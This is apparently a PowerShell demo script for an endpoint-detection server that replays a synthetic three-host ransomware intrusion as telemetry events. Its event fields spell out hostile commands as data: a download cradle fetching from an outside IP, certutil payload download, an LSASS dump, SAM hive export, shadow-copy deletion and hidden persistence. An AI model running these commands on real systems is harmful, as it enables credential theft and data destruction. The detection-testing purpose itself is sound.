#requires -Version 5.1
<#
.SYNOPSIS
    Pawprint 서버에 침해 시나리오를 재생한다(데모·스크린샷·회귀 확인용).

.DESCRIPTION
    센서 없이 서버의 수집 API(/v1/enroll, /v1/events, /v1/heartbeat)를 직접 호출해
    호스트 3대에서 벌어지는 한 건의 침해를 시간 순서대로 넣는다. 이벤트는 실제 센서가
    보내는 것과 같은 계약(contract.EventBatch)이므로 탐지는 전부 서버 룰 엔진이 만든다.

    시나리오(ATT&CK 순서):
      FIN-PC-042  악성 문서 → 인코딩 PowerShell → C2 → LSASS 덤프 → 하이브 추출 → 정찰 → wmic 원격 실행
      FILESRV01   ADMIN$ 페이로드 복사 → PsExec 서비스 → 예약 작업 → 섀도 삭제 → 복구 차단 → 대량 암호화
      DC01        RDP 로그온 → 인코딩 PowerShell → Run 키 영속화

.PARAMETER Server
    서버 주소. 기본값은 로컬 올인원 실행(scripts/run-dev.ps1)의 주소.

.EXAMPLE
    .\scripts\demo-scenario.ps1 -Server http://127.0.0.1:8099
#>
[CmdletBinding()]
param(
    [string] $Server = 'http://127.0.0.1:8099'
)

$ErrorActionPreference = 'Stop'

# ── 공용 헬퍼 ────────────────────────────────────────────────────────────────

# 시나리오의 기준 시각. 모든 이벤트는 여기서부터 초 단위로 흐른다.
$script:BaseTime = (Get-Date).ToUniversalTime().AddMinutes(-24)

function Get-Ns {
    param([int] $OffsetSec)
    $t = $script:BaseTime.AddSeconds($OffsetSec)
    [int64](($t - [datetime]'1970-01-01T00:00:00Z').Ticks * 100)
}

function Invoke-PawPost {
    param([string] $Path, $Body)
    $json = $Body | ConvertTo-Json -Depth 12 -Compress
    $bytes = [System.Text.Encoding]::UTF8.GetBytes($json)
    try {
        Invoke-RestMethod -Method Post -Uri ("{0}{1}" -f $Server, $Path) `
            -ContentType 'application/json' -Body $bytes
    } catch {
        throw ("POST {0} 실패: {1}" -f $Path, $_.Exception.Message)
    }
}

$script:Events = New-Object System.Collections.ArrayList
$script:Seq = 0

# New-PawEvent 는 공통 필드 + 유형별 상세(fields)를 가진 이벤트 하나를 큐에 넣는다.
function New-PawEvent {
    param(
        [Parameter(Mandatory)] [int]    $At,          # 기준 시각으로부터 경과 초
        [Parameter(Mandatory)] [string] $Type,
        [Parameter(Mandatory)] [hashtable] $Host_,
        [hashtable] $Common = @{},
        [hashtable] $Fields = $null,
        [string]    $Tier = 'core'
    )
    $script:Seq++
    $c = @{
        event_id       = ('evt-{0:d5}' -f $script:Seq)
        event_type     = $Type
        timestamp_utc  = (Get-Ns -OffsetSec $At)
        host_id        = $Host_.HostId
        hostname       = $Host_.HostId
        sensor_version = $Host_.SensorVersion
        tier           = $Tier
    }
    foreach ($k in $Common.Keys) { $c[$k] = $Common[$k] }

    $e = @{ common = $c }
    if ($Fields) { $e['fields'] = $Fields }
    [void] $script:Events.Add($e)
}

# ── 호스트 정의 ──────────────────────────────────────────────────────────────

$hosts = @(
    @{ HostId = 'FIN-PC-042'; OS = 'Windows 11 Pro 24H2'; IP = '192.168.10.42'; SensorVersion = '1.3.0-m6'; User = 'ACME\j.park' }
    @{ HostId = 'FILESRV01';  OS = 'Windows Server 2022'; IP = '192.168.10.20'; SensorVersion = '1.3.0-m6'; User = 'ACME\svc_backup' }
    @{ HostId = 'DC01';       OS = 'Windows Server 2022'; IP = '192.168.10.10'; SensorVersion = '1.3.0-m6'; User = 'ACME\Administrator' }
)
$fin = $hosts[0]; $srv = $hosts[1]; $dc = $hosts[2]

Write-Host "[1/4] 호스트 enroll" -ForegroundColor Cyan
foreach ($h in $hosts) {
    $r = Invoke-PawPost '/v1/enroll' @{
        enroll_token   = 'demo'
        hostname       = $h.HostId
        os             = $h.OS
        ip             = $h.IP
        sensor_version = $h.SensorVersion
    }
    Write-Host ("      {0,-11} host_id={1}" -f $h.HostId, $r.host_id)
}

# ── 프로세스 GUID (프로세스 다이어그램의 계보를 만든다) ──────────────────────

$g = @{
    Explorer   = '{F1N-0001-0000-0000-000000000001}'
    Outlook    = '{F1N-0001-0000-0000-000000000002}'
    Winword    = '{F1N-0001-0000-0000-000000000003}'
    Posh       = '{F1N-0001-0000-0000-000000000004}'
    Certutil   = '{F1N-0001-0000-0000-000000000005}'
    Rundll32   = '{F1N-0001-0000-0000-000000000006}'
    Reg        = '{F1N-0001-0000-0000-000000000007}'
    Whoami     = '{F1N-0001-0000-0000-000000000008}'
    Net        = '{F1N-0001-0000-0000-000000000009}'
    Wmic       = '{F1N-0001-0000-0000-00000000000a}'
    SrvSvchost = '{F5V-0002-0000-0000-000000000001}'
    PsExeSvc   = '{F5V-0002-0000-0000-000000000002}'
    SrvCmd     = '{F5V-0002-0000-0000-000000000003}'
    Schtasks   = '{F5V-0002-0000-0000-000000000004}'
    Vssadmin   = '{F5V-0002-0000-0000-000000000005}'
    Bcdedit    = '{F5V-0002-0000-0000-000000000006}'
    Locker     = '{F5V-0002-0000-0000-000000000007}'
    DcWinlogon = '{DC01-003-0000-0000-000000000001}'
    DcPosh     = '{DC01-003-0000-0000-000000000002}'
}

$SYS = 'C:\Windows\System32'

Write-Host "[2/4] 시나리오 이벤트 구성" -ForegroundColor Cyan

# ── FIN-PC-042: 초기 침투 → 자격 증명 접근 → 측면 이동 ──────────────────────

# 정상 업무 프로세스(계보의 뿌리). 룰에 걸리지 않지만 프로세스 다이어그램을 이어 준다.
New-PawEvent -At 0 -Type process_create -Host_ $fin -Common @{
    process_guid = $g.Explorer; pid = 4820; ppid = 1204
    image_path = 'C:\Windows\explorer.exe'; command_line = 'C:\Windows\Explorer.EXE'
    user = $fin.User; integrity_level = 'Medium'; signature_status = 'valid'
}
New-PawEvent -At 12 -Type process_create -Host_ $fin -Common @{
    process_guid = $g.Outlook; parent_process_guid = $g.Explorer; pid = 6312; ppid = 4820
    image_path = 'C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE'
    parent_image_path = 'C:\Windows\explorer.exe'
    command_line = '"OUTLOOK.EXE"'; user = $fin.User; integrity_level = 'Medium'; signature_status = 'valid'
}
New-PawEvent -At 96 -Type process_create -Host_ $fin -Common @{
    process_guid = $g.Winword; parent_process_guid = $g.Outlook; pid = 7044; ppid = 6312
    image_path = 'C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE'
    parent_image_path = 'C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE'
    command_line = '"WINWORD.EXE" /n "C:\Users\j.park\AppData\Local\Temp\invoice_2026Q4.docm"'
    user = $fin.User; integrity_level = 'Medium'; signature_status = 'valid'
}

# PAW-R-0001(Office → 스크립트 인터프리터) + PAW-R-0010(인코딩된 PowerShell)
New-PawEvent -At 108 -Type process_create -Host_ $fin -Tier alert -Common @{
    process_guid = $g.Posh; parent_process_guid = $g.Winword; pid = 7188; ppid = 7044
    image_path = "$SYS\WindowsPowerShell\v1.0\powershell.exe"
    parent_image_path = 'C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE'
    command_line = 'powershell.exe -nop -w hidden -enc JABjAD0AbgBlAHcALQBvAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQA'
    user = $fin.User; integrity_level = 'Medium'; signature_status = 'valid'
} -Fields @{ local_rule_id = 'PAW-R-0010'; local_level = 'high'; local_mode = 'tag' }

# PAW-B-0006(DNS 질의) + PAW-R-0100(DNS 터널링 의심, 긴 레이블)
New-PawEvent -At 112 -Type dns_query -Host_ $fin -Common @{
    process_guid = $g.Posh; pid = 7188; image_path = "$SYS\WindowsPowerShell\v1.0\powershell.exe"; user = $fin.User
} -Fields @{
    domain = 'aGVsbG8tcGF3cHJpbnQtZGVtby1jMi1jaGFubmVs.cdn-metrics.example'
    query_type = 'TXT'; resolved_ip = '185.212.47.19'
}

# 외부 C2 로의 아웃바운드 연결(PAW-R-0101 은 experimental 이라 비활성 — 타임라인 문맥용)
New-PawEvent -At 118 -Type network_connect -Host_ $fin -Common @{
    process_guid = $g.Posh; pid = 7188; image_path = "$SYS\WindowsPowerShell\v1.0\powershell.exe"; user = $fin.User
} -Fields @{ direction = 'outbound'; protocol = 'tcp'; dst_ip = '185.212.47.19'; dst_port = 443; src_port = 51233 }

# PAW-R-0011(PowerShell 다운로드 크래들)
New-PawEvent -At 126 -Type process_create -Host_ $fin -Tier alert -Common @{
    process_guid = $g.Posh; parent_process_guid = $g.Winword; pid = 7188; ppid = 7044
    image_path = "$SYS\WindowsPowerShell\v1.0\powershell.exe"
    parent_image_path = 'C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE'
    command_line = "powershell.exe -nop -w hidden IEX (New-Object Net.WebClient).DownloadString('http://185.212.47.19/a.ps1')"
    user = $fin.User; integrity_level = 'Medium'; signature_status = 'valid'
} -Fields @{ local_rule_id = 'PAW-R-0011'; local_level = 'high'; local_mode = 'tag' }

# PAW-R-0043(certutil LOLBin) + PAW-R-0002(Office → LOLBin 다운로더)
New-PawEvent -At 150 -Type process_create -Host_ $fin -Tier alert -Common @{
    process_guid = $g.Certutil; parent_process_guid = $g.Winword; pid = 7320; ppid = 7044
    image_path = "$SYS\certutil.exe"
    parent_image_path = 'C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE'
    command_line = 'certutil.exe -urlcache -split -f http://185.212.47.19/svc.exe C:\Users\Public\svc.exe'
    user = $fin.User; integrity_level = 'Medium'; signature_status = 'valid'
} -Fields @{ local_rule_id = 'PAW-R-0043'; local_level = 'high'; local_mode = 'tag' }

# T2 문맥(미서명 모듈 로드) — 탐지 창 안이라 함께 올라온 이벤트
New-PawEvent -At 154 -Type image_load -Host_ $fin -Tier context -Common @{
    process_guid = $g.Certutil; pid = 7320; image_path = "$SYS\certutil.exe"; user = $fin.User
    signature_status = 'unsigned'
} -Fields @{ module_path = 'C:\Users\Public\svc.dll'; sha256 = 'c1f3a9e0b7d24a5f8e6b0c93d41a7f28b5e9c0d3a6f1b8e2c7d4a9f0b3e6c1d8' }

# PAW-R-0060(comsvcs MiniDump 로 LSASS 덤프) — critical
New-PawEvent -At 188 -Type process_create -Host_ $fin -Tier alert -Common @{
    process_guid = $g.Rundll32; parent_process_guid = $g.Posh; pid = 7412; ppid = 7188
    image_path = "$SYS\rundll32.exe"
    parent_image_path = "$SYS\WindowsPowerShell\v1.0\powershell.exe"
    command_line = 'rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 712 C:\Users\Public\lsass.dmp full'
    user = $fin.User; integrity_level = 'High'; signature_status = 'valid'
} -Fields @{ local_rule_id = 'PAW-R-0060'; local_level = 'critical'; local_mode = 'kill' }

# PAW-R-0061(LSASS 메모리 접근) — critical
New-PawEvent -At 190 -Type process_access -Host_ $fin -Tier alert -Common @{
    process_guid = $g.Rundll32; pid = 7412; image_path = "$SYS\rundll32.exe"
    user = $fin.User; integrity_level = 'High'
} -Fields @{
    target_image = "$SYS\lsass.exe"; target_pid = 712; access = '0x1410'
    call_trace = 'ntdll.dll+9d6f4|KERNELBASE.dll+2a1c3|comsvcs.dll+1be20'
}

# PAW-R-0062(SAM/SYSTEM 하이브 저장)
New-PawEvent -At 214 -Type process_create -Host_ $fin -Tier alert -Common @{
    process_guid = $g.Reg; parent_process_guid = $g.Posh; pid = 7560; ppid = 7188
    image_path = "$SYS\reg.exe"; parent_image_path = "$SYS\WindowsPowerShell\v1.0\powershell.exe"
    command_line = 'reg.exe save hklm\sam C:\Users\Public\sam.hiv'
    user = $fin.User; integrity_level = 'High'; signature_status = 'valid'
} -Fields @{ local_rule_id = 'PAW-R-0062'; local_level = 'high'; local_mode = 'tag' }

# 정찰(PAW-R-0070 은 experimental — 프로세스 계보·타임라인 문맥용)
New-PawEvent -At 240 -Type process_create -Host_ $fin -Common @{
    process_guid = $g.Whoami; parent_process_guid = $g.Posh; pid = 7604; ppid = 7188
    image_path = "$SYS\whoami.exe"; parent_image_path = "$SYS\WindowsPowerShell\v1.0\powershell.exe"
    command_line = 'whoami.exe /all'; user = $fin.User; integrity_level = 'High'; signature_status = 'valid'
}
New-PawEvent -At 252 -Type process_create -Host_ $fin -Common @{
    process_guid = $g.Net; parent_process_guid = $g.Posh; pid = 7632; ppid = 7188
    image_path = "$SYS\net.exe"; parent_image_path = "$SYS\WindowsPowerShell\v1.0\powershell.exe"
    command_line = 'net.exe group "Domain Admins" /domain'; user = $fin.User
    integrity_level = 'High'; signature_status = 'valid'
}

# PAW-R-0081(wmic /node 원격 프로세스 생성) — 측면 이동 시작점
New-PawEvent -At 300 -Type process_create -Host_ $fin -Tier alert -Common @{
    process_guid = $g.Wmic; parent_process_guid = $g.Posh; pid = 7760; ppid = 7188
    image_path = "$SYS\wbem\WMIC.exe"; parent_image_path = "$SYS\WindowsPowerShell\v1.0\powershell.exe"
    command_line = 'wmic.exe /node:192.168.10.20 /user:ACME\svc_backup process call create "cmd.exe /c C:\Windows\svc.exe"'
    user = $fin.User; integrity_level = 'High'; signature_status = 'valid'
} -Fields @{ local_rule_id = 'PAW-R-0081'; local_level = 'high'; local_mode = 'tag'; dst_ip = '192.168.10.20' }

# ── FILESRV01: 페이로드 복사 → PsExec → 영속화 → 파괴 ───────────────────────

New-PawEvent -At 306 -Type auth_logon -Host_ $srv -Common @{
    pid = 820; image_path = "$SYS\svchost.exe"; user = $srv.User
} -Fields @{ logon_type = 3; src_host = 'FIN-PC-042'; src_ip = '192.168.10.42'; target_user = 'ACME\svc_backup'; result = 'success' }

# PAW-R-0084(ADMIN$ 관리 공유로 실행 파일 복사)
New-PawEvent -At 312 -Type file_event -Host_ $srv -Tier alert -Common @{
    process_guid = $g.SrvSvchost; pid = 820; image_path = "$SYS\svchost.exe"; user = $srv.User
} -Fields @{
    file_operation = 'create'; file_path = '\\192.168.10.20\ADMIN$\svc.exe'
    file_size = 284160; sha256 = '9b3e7c10d4a28f65b0e9c3d71a4e8b02f6c9d3a7e1b4f8c0d9a2e5b7c3f1d6a08'
}

# PAW-R-0080(PsExec 유형 서비스 실행) + PAW-B-0001(서비스 설치)
New-PawEvent -At 330 -Type service_install -Host_ $srv -Common @{
    pid = 696; image_path = "$SYS\services.exe"; user = 'NT AUTHORITY\SYSTEM'
} -Fields @{ service_name = 'PSEXESVC'; service_path = 'C:\Windows\PSEXESVC.exe'; start_type = 'demand' }

New-PawEvent -At 334 -Type process_create -Host_ $srv -Tier alert -Common @{
    process_guid = $g.PsExeSvc; pid = 3188; ppid = 696
    image_path = 'C:\Windows\PSEXESVC.exe'; parent_image_path = "$SYS\services.exe"
    command_line = 'C:\Windows\PSEXESVC.exe'; user = 'NT AUTHORITY\SYSTEM'
    integrity_level = 'System'; signature_status = 'valid'
} -Fields @{ local_rule_id = 'PAW-R-0080'; local_level = 'high'; local_mode = 'tag' }

New-PawEvent -At 338 -Type named_pipe -Host_ $srv -Tier alert -Common @{
    process_guid = $g.PsExeSvc; pid = 3188; image_path = 'C:\Windows\PSEXESVC.exe'; user = 'NT AUTHORITY\SYSTEM'
} -Fields @{ pipe_name = '\psexesvc'; pipe_operation = 'create' }

New-PawEvent -At 342 -Type process_create -Host_ $srv -Tier alert -Common @{
    process_guid = $g.SrvCmd; parent_process_guid = $g.PsExeSvc; pid = 3244; ppid = 3188
    image_path = "$SYS\cmd.exe"; parent_image_path = 'C:\Windows\PSEXESVC.exe'
    command_line = 'cmd.exe /c C:\Windows\svc.exe -install'; user = 'NT AUTHORITY\SYSTEM'
    integrity_level = 'System'; signature_status = 'valid'
}

# PAW-R-0021(의심스러운 예약 작업) + PAW-B-0002(예약 작업 생성)
New-PawEvent -At 360 -Type process_create -Host_ $srv -Tier alert -Common @{
    process_guid = $g.Schtasks; parent_process_guid = $g.SrvCmd; pid = 3312; ppid = 3244
    image_path = "$SYS\schtasks.exe"; parent_image_path = "$SYS\cmd.exe"
    command_line = 'schtasks.exe /create /tn "MicrosoftEdgeUpdateTaskCore" /tr "powershell.exe -nop -w hidden -f C:\Users\Public\sync.ps1" /sc onlogon /ru SYSTEM'
    user = 'NT AUTHORITY\SYSTEM'; integrity_level = 'System'; signature_status = 'valid'
}
New-PawEvent -At 362 -Type scheduled_task -Host_ $srv -Common @{
    pid = 3312; image_path = "$SYS\schtasks.exe"; user = 'NT AUTHORITY\SYSTEM'
} -Fields @{
    task_name = '\MicrosoftEdgeUpdateTaskCore'
    task_command = 'powershell.exe -nop -w hidden -f C:\Users\Public\sync.ps1'
    task_trigger = 'onlogon'; run_as = 'SYSTEM'
}

# PAW-R-0120(볼륨 섀도 복사본 삭제) — critical
New-PawEvent -At 900 -Type process_create -Host_ $srv -Tier alert -Common @{
    process_guid = $g.Vssadmin; parent_process_guid = $g.SrvCmd; pid = 4120; ppid = 3244
    image_path = "$SYS\vssadmin.exe"; parent_image_path = "$SYS\cmd.exe"
    command_line = 'vssadmin.exe delete shadows /all /quiet'; user = 'NT AUTHORITY\SYSTEM'
    integrity_level = 'System'; signature_status = 'valid'
} -Fields @{ local_rule_id = 'PAW-R-0120'; local_level = 'critical'; local_mode = 'kill' }

# PAW-R-0121(bcdedit 복구 비활성화)
New-PawEvent -At 912 -Type process_create -Host_ $srv -Tier alert -Common @{
    process_guid = $g.Bcdedit; parent_process_guid = $g.SrvCmd; pid = 4168; ppid = 3244
    image_path = "$SYS\bcdedit.exe"; parent_image_path = "$SYS\cmd.exe"
    command_line = 'bcdedit.exe /set {default} recoveryenabled no'; user = 'NT AUTHORITY\SYSTEM'
    integrity_level = 'System'; signature_status = 'valid'
} -Fields @{ local_rule_id = 'PAW-R-0121'; local_level = 'high'; local_mode = 'tag' }

# 대량 암호화(랜섬 지표) — 확장자 변경 파일 이벤트 연속
$targets = @(
    '2026_결산.xlsx', '급여대장_11월.xlsx', '계약서_ACME.docx', '감사보고서.pdf',
    '인사기록.accdb', '백업_설정.bak', '거래처목록.csv', '회의록_1120.docx'
)
for ($i = 0; $i -lt $targets.Count; $i++) {
    New-PawEvent -At (960 + $i * 3) -Type file_event -Host_ $srv -Tier alert -Common @{
        process_guid = $g.Locker; pid = 4320; image_path = 'C:\Windows\svc.exe'
        user = 'NT AUTHORITY\SYSTEM'; signature_status = 'unsigned'
    } -Fields @{
        file_operation = 'rename'
        old_file_path  = ('D:\Shares\Finance\{0}' -f $targets[$i])
        file_path      = ('D:\Shares\Finance\{0}.locked' -f $targets[$i])
        file_size      = (120000 + $i * 7919)
    }
}

# ── DC01: RDP 로그온 → 인코딩 PowerShell → Run 키 영속화 ────────────────────

New-PawEvent -At 1020 -Type auth_logon -Host_ $dc -Common @{
    process_guid = $g.DcWinlogon; pid = 780; image_path = "$SYS\winlogon.exe"; user = 'NT AUTHORITY\SYSTEM'
} -Fields @{ logon_type = 10; src_host = 'FILESRV01'; src_ip = '192.168.10.20'; target_user = 'ACME\Administrator'; result = 'success' }

New-PawEvent -At 1044 -Type process_create -Host_ $dc -Tier alert -Common @{
    process_guid = $g.DcPosh; parent_process_guid = $g.DcWinlogon; pid = 5120; ppid = 780
    image_path = "$SYS\WindowsPowerShell\v1.0\powershell.exe"; parent_image_path = "$SYS\winlogon.exe"
    command_line = 'powershell.exe -nop -w hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA'
    user = $dc.User; integrity_level = 'High'; signature_status = 'valid'
} -Fields @{ local_rule_id = 'PAW-R-0010'; local_level = 'high'; local_mode = 'tag' }

# PAW-R-0020(Run 키 자동 실행 영속화)
New-PawEvent -At 1060 -Type registry_event -Host_ $dc -Tier alert -Common @{
    process_guid = $g.DcPosh; pid = 5120
    image_path = "$SYS\WindowsPowerShell\v1.0\powershell.exe"; user = $dc.User
} -Fields @{
    registry_operation = 'set_value'
    registry_key   = 'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run'
    registry_value = 'EdgeSync'
    registry_data  = 'powershell.exe -nop -w hidden -f C:\Users\Public\sync.ps1'
}

# ── 전송 ─────────────────────────────────────────────────────────────────────

Write-Host ("[3/4] 이벤트 {0}건 업로드" -f $script:Events.Count) -ForegroundColor Cyan

# 실제 센서처럼 배치로 나눠 보낸다(배치당 최대 16건).
$all = @($script:Events)
$batchSize = 16
$sent = 0; $detections = 0
for ($i = 0; $i -lt $all.Count; $i += $batchSize) {
    $slice = $all[$i..([Math]::Min($i + $batchSize - 1, $all.Count - 1))]
    $r = Invoke-PawPost '/v1/events' @{ events = $slice; dropped = 0 }
    $sent += [int] $r.received
    $detections += [int] $r.detections
}
Write-Host ("      received={0} detections={1}" -f $sent, $detections)

Write-Host "[4/4] heartbeat (수집 등급 통계)" -ForegroundColor Cyan
$hb = @(
    @{ H = $fin; Alert = 9;  Core = 1180; Context = 113; Dropped = 38204; Queue = 142 }
    @{ H = $srv; Alert = 14; Core = 2042; Context = 86;  Dropped = 51877; Queue = 311 }
    @{ H = $dc;  Alert = 2;  Core = 964;  Context = 24;  Dropped = 22613; Queue = 57 }
)
foreach ($x in $hb) {
    Invoke-PawPost '/v1/heartbeat' @{
        host_id        = $x.H.HostId
        sensor_version = $x.H.SensorVersion
        driver_ok      = $true
        queue_len      = $x.Queue
        dropped        = 0
        isolated       = $false
        tier_alert     = $x.Alert
        tier_core      = $x.Core
        tier_context   = $x.Context
        tier_dropped   = $x.Dropped
        dropped_by_type = @{
            image_load   = [int]($x.Dropped * 0.61)
            file_event   = [int]($x.Dropped * 0.28)
            thread_create = [int]($x.Dropped * 0.11)
        }
    } | Out-Null
    Write-Host ("      {0,-11} alert={1} core={2} context={3} dropped={4}" -f $x.H.HostId, $x.Alert, $x.Core, $x.Context, $x.Dropped)
}

Write-Host "[5/5] 대응 (분석가 승인 명령 + 센서 로컬 자동 대응 보고)" -ForegroundColor Cyan

# 분석가가 콘솔에서 승인한 명령. 서버가 큐에 넣고 센서가 폴링해 가져간다.
Invoke-PawPost '/api/commands' @{
    type      = 'KILL_PROCESS'
    host_id   = $fin.HostId
    issued_by = 'analyst'
    threat_id = ('THR-{0}-{1}' -f $fin.HostId, $g.Rundll32)
    args      = @{ pid = '7412'; process_guid = $g.Rundll32; image_path = "$SYS\rundll32.exe" }
} | Out-Null

Invoke-PawPost '/api/commands' @{
    type      = 'ISOLATE_HOST'
    host_id   = $srv.HostId
    issued_by = 'analyst'
    threat_id = ('THR-{0}-{1}' -f $srv.HostId, $g.Locker)
    args      = @{ reason = 'ransomware encryption in progress' }
} | Out-Null

# 센서가 번들 kill 룰로 스스로 끊은 건에 대한 보고(AUTO_RESPONSE_DESIGN §5).
# 서버가 발행한 적 없는 command_id(LOCAL-<event_id>-<rule_id>)라 완료 레코드로 기록된다.
$localResults = @(
    @{ Cmd = 'LOCAL-evt-00010-PAW-R-0060'; Host = $fin.HostId; Guid = $g.Rundll32; Rule = 'PAW-R-0060'
       Msg = 'terminated pid 7412 (rundll32.exe) in 2ms' }
    @{ Cmd = 'LOCAL-evt-00028-PAW-R-0120'; Host = $srv.HostId; Guid = $g.Vssadmin; Rule = 'PAW-R-0120'
       Msg = 'dry-run (policy.enforce=0): would terminate pid 4120 (vssadmin.exe)' }
)
foreach ($r in $localResults) {
    Invoke-PawPost '/v1/results' @{
        command_id   = $r.Cmd
        state        = 'DONE'
        message      = $r.Msg
        completed_at = (Get-Ns -OffsetSec 1100)
        host_id      = $r.Host
        process_guid = $r.Guid
        rule_id      = $r.Rule
    } | Out-Null
    Write-Host ("      {0}" -f $r.Cmd)
}

Write-Host ""
Write-Host ("완료. 콘솔: {0}/" -f $Server) -ForegroundColor Green
